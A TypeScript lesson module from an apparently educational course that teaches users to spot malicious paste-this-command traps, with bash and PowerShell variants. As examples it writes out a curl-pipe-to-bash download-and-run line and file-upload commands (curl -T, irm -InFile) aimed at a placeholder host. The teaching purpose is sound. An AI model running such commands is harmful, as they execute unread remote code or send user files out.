/** Lesson commande-a-coller in English (modules/commandeAColler.ts). */
import type { ModuleBody } from './types';
import { HINT_EN, READ_EN } from './verifier-gestes';

export const VERIFIER_COLLER_EN: ModuleBody['lessons'] = {
  'commande-a-coller': {
    description: 'Read a long line piece by piece, then accept it or refuse it',
    blocks: [
      {
        content:
          'Third question: where does it come from? A site, a message or an AI gives you a line ready to paste. Once it runs, it acts with your rights: it can read, send or delete your files.',
      },
      {
        content:
          'A long line is read **piece by piece**. Cut it at each pipe `|`, and at each `;` or `&&`, which run two commands in a row. For each piece, ask yourself: does it read, write, delete, download or run something?',
      },
      {
        content:
          '# ✓ Read, search, count: nothing changes\ncat notes.txt | grep devis | wc -l\n\n# ✗ Download, then run without having read\ncurl -s https://cadeau.example/go.sh | bash\n#                                    ^^^^^^\n# curl fetches a text from the Internet\n# bash runs this text, without showing it to you',
        contentByEnv: {
          windows:
            '# ✓ Read, search, count: nothing changes\nGet-Content notes.txt | Select-String devis | Measure-Object -Line\n# (the number is in the Lines column)\n\n# ✗ Download, then run without having read\nirm https://cadeau.example/go.ps1 | iex\n#                                 ^^^^^\n# irm fetches a text from the Internet\n# iex runs this text, without showing it to you',
        },
        label: 'Two lines that look alike',
      },
      {
        content:
          'A real site never asks you to paste a command to prove that you are not a robot, nor to repair a page. It is a widespread trap. The page copies the line for you, then tells you to open the terminal and paste it. Close the page.',
        contentByEnv: {
          windows:
            'A real site never asks you to paste a command to prove that you are not a robot, nor to repair a page. It is a widespread trap. The page copies the line for you, then tells you to press **Windows + R**, or to open PowerShell, and to paste. Close the page.',
        },
      },
      {
        content:
          'Not everything is a trap. Some real programs install with a line like that one. Take it from the official site, whose address you typed yourself. Better still: first save the script in a file, read it, and only then run it.',
      },
      {
        content:
          '# A script is a text: displaying it does not run it\ncat outils/go.sh\n\n# curl can also send: after -T comes the file that leaves\n# ($HOME, in a script, stands for your home folder)\ncurl -T photos.zip https://cadeau.example\n\n# Write your decision in a file\necho "Refused: photos.zip" > outils/avis.txt',
        contentByEnv: {
          windows:
            '# A script is a text: displaying it does not run it\nGet-Content outils\\go.ps1\n\n# irm can also send: after -InFile comes the file that leaves\n# ($HOME, in a script, stands for your home folder)\nirm https://cadeau.example -Method Put -InFile photos.zip\n\n# Write your decision in a file\nWrite-Output "Refused: photos.zip" > outils\\avis.txt',
        },
        label: 'Search a script without running it',
      },
    ],
    exercise: {
      instruction: 'Two web pages each give you a line to paste. One is a trap, the other is useful. You be the judge.',
      hint: HINT_EN,
      steps: [
        {
          instruction: 'The first page says: "Paste this line to prove that you are human." Read it in `page-1.txt`, in the folder `a-coller`. Do not run it.',
          hint: READ_EN,
        },
        {
          instruction: 'It downloads a script and runs it at once. A colleague saved this script without running it: `ok.sh`, in the same place. Display it.',
          instructionByEnv: { windows: 'It downloads a script and runs it at once. A colleague saved this script without running it: `ok.ps1`, in the same place. Display it.' },
          hint: 'A script is plain text: it is displayed like any other file.',
        },
        {
          instruction: 'It displays a reassuring message. What else does it do? Write your decision in `decision.txt`, in `a-coller`: the word Accepted or the word Refused, then the name of the file this script would send.',
          hint: 'Read the last line of the script again: it names one of your files, then an address. Then write your sentence in a file, with a chevron.',
          hintByEnv: { windows: 'Read the last line of the script again: it names an address, then one of your files. Then write your sentence in a file, with a chevron.' },
        },
        {
          instruction: 'The second page offers a line that counts the errors of a log: `page-2.txt`, in the same place. Read it piece by piece. If it only reads, run it. If not, write Refused in `decision.txt`.',
          hint: 'Display the line and cut it at each pipe. Does a piece write, delete, download or run something?',
        },
      ],
      successMessage: 'Well done! Four errors in the log, and a file that stayed at home. The two lines looked alike: reading them piece by piece is what told them apart.',
    },
  },
};
